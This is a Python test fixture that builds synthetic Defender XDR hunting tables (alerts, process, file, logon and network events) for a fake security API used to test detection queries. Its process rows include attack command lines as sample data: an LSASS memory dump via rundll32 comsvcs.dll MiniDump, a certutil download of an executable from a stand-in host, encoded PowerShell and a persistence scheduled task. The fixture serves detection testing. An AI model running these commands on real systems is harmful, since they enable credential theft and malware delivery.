"""Synthetic Defender XDR advanced hunting tables: what the fake security API answers from, and what it loads into
the Kusto emulator (assistant authoring decision 25).

Small enough to count by hand: tests/fixtures/hunting/expected/ holds what each accepted corpus query returns over
these rows, worked out from the rows below, not recorded from a run. The fake's clock stands still at NOW (sent to the
emulator as `query_now`), so `ago()` and the request's Timespan mean the same thing on every run. Hosts, accounts,
hashes and addresses are invented (`.invalid`, `example.net`, documentation ranges).

Each table has every column the catalog (app/detection/kql_schema.py) lists for it, typed by `column_type`: the
catalog has names only, so the types follow the Microsoft Learn schema pages by name, from memory and unchecked
against a tenant. A row leaves out the columns it doesn't need; they are null.
"""

import json
from datetime import UTC, datetime, timedelta
from typing import Any

from app.detection.kql_schema import CATALOG

NOW = datetime(2026, 12, 1, 12, 0, tzinfo=UTC)

_DATETIME = {"Timestamp", "ProcessCreationTime", "InitiatingProcessCreationTime", "InitiatingProcessParentCreationTime"}
_LONG = {"FileSize", "InitiatingProcessFileSize", "ProcessId", "InitiatingProcessId", "InitiatingProcessParentId",
         "LogonId", "LogonID", "InitiatingProcessLogonId", "InitiatingProcessSessionId", "CreatedProcessSessionId",
         "ReportId", "ProcessUniqueId", "InitiatingProcessUniqueId"}
_INT = {"LocalPort", "RemotePort", "RequestSourcePort", "ApplicationId"}
_BOOL = {"IsAzureInfoProtectionApplied", "IsInitiatingProcessRemoteSession", "IsLocalAdmin", "IsProcessRemoteSession"}
_DYNAMIC = {"AdditionalFields"}


def column_type(name: str) -> str:
    for names, kind in ((_DATETIME, "datetime"), (_LONG, "long"), (_INT, "int"), (_BOOL, "bool"),
                        (_DYNAMIC, "dynamic")):
        if name in names:
            return kind
    return "string"


def schema(table: str) -> list[tuple[str, str]]:
    """The table's catalog columns with their types. A name that isn't an identifier is a leftover of the catalog's
    generator (IdentityInfo's carry markdown, such as "Timestamp` [*](#mdi-only)") and is left out."""
    return [(name, column_type(name)) for name in CATALOG[table] if name.isidentifier()]


def _at(hours_ago: float) -> datetime:
    return NOW - timedelta(hours=hours_ago)


# The alerts: id, title, severity, category, hours before the clock, ATT&CK techniques. AlertInfo holds them as
# advanced hunting does; defender_alerts.py serves the same alerts as Graph's alerts_v2 does.
ALERTS = [
    ("da0001", "Suspicious PowerShell command line", "High", "Execution", 2, ["T1059.001"]),
    ("da0002", "Credential dumping from LSASS memory", "High", "CredentialAccess", 5, ["T1003.001"]),
    ("da0003", "Unusual sign-in from a new country", "Medium", "InitialAccess", 20, ["T1078"]),
    ("da0004", "Scheduled task created for persistence", "Medium", "Persistence", 30, ["T1053.005"]),
    ("da0005", "Known hacktool downloaded", "Low", "Execution", 100, []),
    ("da0006", "Phishing email delivered to a mailbox", "Informational", "InitialAccess", 400, ["T1566"]),
]


def _alerts() -> list[dict[str, Any]]:
    return [{"Timestamp": _at(hours), "AlertId": alert_id, "Title": title, "Category": category,
             "Severity": severity, "ServiceSource": "Microsoft Defender for Endpoint", "DetectionSource": "EDR",
             "AttackTechniques": json.dumps(techniques)}
            for alert_id, title, severity, category, hours, techniques in ALERTS]


def _evidence() -> list[dict[str, Any]]:
    common = {"ServiceSource": "Microsoft Defender for Endpoint", "DetectionSource": "EDR"}
    return [
        {**common, "Timestamp": _at(2), "AlertId": "da0001", "Title": "Suspicious PowerShell command line",
         "Severity": "High", "EntityType": "Process", "EvidenceRole": "Impacted", "DeviceName": "ws-fin-07",
         "FileName": "powershell.exe", "ProcessCommandLine": "powershell.exe -enc SQBFAFgA"},
        {**common, "Timestamp": _at(5), "AlertId": "da0002", "Title": "Credential dumping from LSASS memory",
         "Severity": "High", "EntityType": "File", "EvidenceRole": "Impacted", "DeviceName": "ws-fin-07",
         "FileName": "lsass.dmp", "SHA256": "a" * 64},
        {**common, "Timestamp": _at(5), "AlertId": "da0002", "Title": "Credential dumping from LSASS memory",
         "Severity": "High", "EntityType": "Machine", "EvidenceRole": "Impacted", "DeviceName": "ws-fin-07"},
        {**common, "Timestamp": _at(30), "AlertId": "da0004", "Title": "Scheduled task created for persistence",
         "Severity": "Medium", "EntityType": "File", "EvidenceRole": "Related", "DeviceName": "srv-app-02",
         "FileName": "u.exe", "SHA256": "b" * 64},
    ]


def _processes() -> list[dict[str, Any]]:
    rows = [
        ("ws-fin-07", "powershell.exe", "powershell.exe -enc SQBFAFgA", "explorer.exe", "user1", 1),
        ("ws-fin-07", "rundll32.exe", r"rundll32.exe comsvcs.dll, MiniDump 624 C:\Temp\lsass.dmp full", "cmd.exe",
         "user1", 4),
        ("srv-app-02", "schtasks.exe", r"schtasks /create /tn Updater /tr C:\Users\Public\u.exe /sc onlogon",
         "cmd.exe", "svc-app", 29),
        ("ws-hr-11", "certutil.exe", "certutil -urlcache -split -f http://example.invalid/t.exe t.exe",
         "powershell.exe", "user2", 99),
        ("ws-hr-11", "pwsh.exe", "pwsh -EncodedCommand ZQBjAGgAbwA=", "cmd.exe", "user2", 50),
        ("ws-dev-03", "powershell.exe", "powershell.exe -File build.ps1", "devenv.exe", "dev1", 10),
        ("ws-dev-03", "cmd.exe", "cmd.exe /c echo externaldata is only text here", "explorer.exe", "dev1", 3),
    ]
    return [{"Timestamp": _at(hours), "DeviceId": f"d-{device}", "DeviceName": device, "ActionType": "ProcessCreated",
             "FileName": name, "ProcessCommandLine": command, "InitiatingProcessFileName": parent,
             "AccountName": account, "AccountDomain": "corp"}
            for device, name, command, parent, account, hours in rows]


def _files() -> list[dict[str, Any]]:
    rows = [
        ("ws-fin-07", "FileCreated", "lsass.dmp", r"C:\Temp\lsass.dmp", 52_428_800, "1" * 40, 4),
        ("ws-hr-11", "FileCreated", "t.exe", r"C:\Users\user2\t.exe", 4096, "2" * 40, 99),
        ("ws-fin-07", "FileModified", "rundll32.exe", r"C:\Windows\System32\rundll32.exe", 1000, "3" * 40, 6),
        ("srv-app-02", "FileCreated", "rundll32.exe", r"C:\Users\Public\rundll32.exe", 71_680, "4" * 40, 30),
    ]
    return [{"Timestamp": _at(hours), "DeviceId": f"d-{device}", "DeviceName": device, "ActionType": action,
             "FileName": name, "FolderPath": path, "FileSize": size, "SHA1": sha1}
            for device, action, name, path, size, sha1, hours in rows]


def _logons() -> list[dict[str, Any]]:
    rows = [("ws-fin-07", datetime(2026, 12, 1, 3, 10, tzinfo=UTC)), ("ws-fin-07", datetime(2026, 12, 1, 4, 0, tzinfo=UTC)),
            ("srv-app-02", datetime(2026, 12, 1, 9, 0, tzinfo=UTC)), ("ws-hr-11", datetime(2026, 11, 30, 2, 30, tzinfo=UTC))]
    return [{"Timestamp": at, "DeviceId": f"d-{device}", "DeviceName": device, "ActionType": "LogonSuccess",
             "LogonType": "Interactive", "AccountName": "user1"} for device, at in rows]


def _network() -> list[dict[str, Any]]:
    rows = [
        ("ws-fin-07", "ConnectionSuccess", "Public", 443, "https://example.net/login", "chrome.exe --evaluate", 3),
        ("ws-fin-07", "ConnectionSuccess", "Public", 4444, "", "rundll32.exe", 4),
        ("ws-hr-11", "ConnectionSuccess", "Public", 4444, "", "certutil.exe", 99),
        ("ws-hr-11", "ConnectionSuccess", "Private", 4444, "", "certutil.exe", 98),
        ("srv-app-02", "ConnectionSuccess", "Public", 8443, "https://example.net/api", 'curl.exe say "search" now', 29),
        ("srv-app-02", "ConnectionFailed", "Public", 22, "", "ssh.exe", 28),
        ("ws-dev-03", "ConnectionSuccess", "Public", 53, "", "svchost.exe", 2),
    ]
    return [{"Timestamp": _at(hours), "DeviceId": f"d-{device}", "DeviceName": device, "ActionType": action,
             "RemoteIPType": ip_type, "RemoteIP": "203.0.113.10" if ip_type == "Public" else "10.0.0.5",
             "RemotePort": port, "RemoteUrl": url, "Protocol": "Tcp", "InitiatingProcessCommandLine": command}
            for device, action, ip_type, port, url, command, hours in rows]


def _events() -> list[dict[str, Any]]:
    return [{"Timestamp": _at(3), "DeviceId": "d-ws-fin-07", "DeviceName": "ws-fin-07", "ActionType": "AntivirusDetection",
             "AdditionalFields": {"find": "x", "Key": "y"}},
            {"Timestamp": _at(29), "DeviceId": "d-srv-app-02", "DeviceName": "srv-app-02",
             "ActionType": "AntivirusDetection", "AdditionalFields": {"find": "z"}}]


def tables() -> dict[str, list[dict[str, Any]]]:
    return {"AlertInfo": _alerts(), "AlertEvidence": _evidence(), "DeviceProcessEvents": _processes(),
            "DeviceFileEvents": _files(), "DeviceLogonEvents": _logons(), "DeviceNetworkEvents": _network(),
            "DeviceEvents": _events()}


def oldest(rows: list[dict[str, Any]]) -> datetime:
    return min(row["Timestamp"] for row in rows)
